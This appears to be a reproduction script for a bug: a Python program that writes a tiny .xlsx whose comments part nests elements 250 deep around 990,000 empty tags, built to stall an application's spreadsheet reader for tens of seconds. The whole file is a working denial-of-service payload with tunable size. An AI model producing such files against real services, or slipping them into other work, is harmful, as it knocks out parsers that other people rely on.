"""Build a small .xlsx that the app's own spreadsheet reader takes well over 30 seconds to read (about 45 s on a
cloud machine): its comments part holds <comment> inside <comment> 250 deep, the innermost holding 990,000 empty <t/>.
The file is about 5 KB. It holds no macro, no link and no data: only repeated empty elements.

Usage: python make_stall_xlsx.py <out path> [depth] [width]"""

import sys
import zipfile

S = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"'
R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
PKG = "http://schemas.openxmlformats.org/package/2006/relationships"


def build(out: str, depth: int = 250, width: int = 990_000) -> None:
    parts = [
        (
            "xl/workbook.xml",
            f'<workbook {S} xmlns:r="{R}"><sheets><sheet name="s1" sheetId="1" r:id="rId1"/></sheets></workbook>',
        ),
        (
            "xl/_rels/workbook.xml.rels",
            f'<Relationships xmlns="{PKG}"><Relationship Id="rId1" Type="http://x/worksheet" '
            f'Target="worksheets/sheet1.xml"/></Relationships>',
        ),
        (
            "xl/worksheets/sheet1.xml",
            f'<worksheet {S}><sheetData><row r="1"><c r="A1"><v>1</v></c></row></sheetData></worksheet>',
        ),
        (
            "xl/worksheets/_rels/sheet1.xml.rels",
            f'<Relationships xmlns="{PKG}"><Relationship Id="rId1" Type="http://x/comments" '
            f'Target="../comments1.xml"/></Relationships>',
        ),
        (
            "xl/comments1.xml",
            f"<comments {S}>" + "<comment>" * depth + "<t/>" * width + "</comment>" * depth + "</comments>",
        ),
    ]
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as archive:
        for name, body in parts:
            archive.writestr(name, body)


if __name__ == "__main__":
    build(sys.argv[1], *(int(n) for n in sys.argv[2:4]))
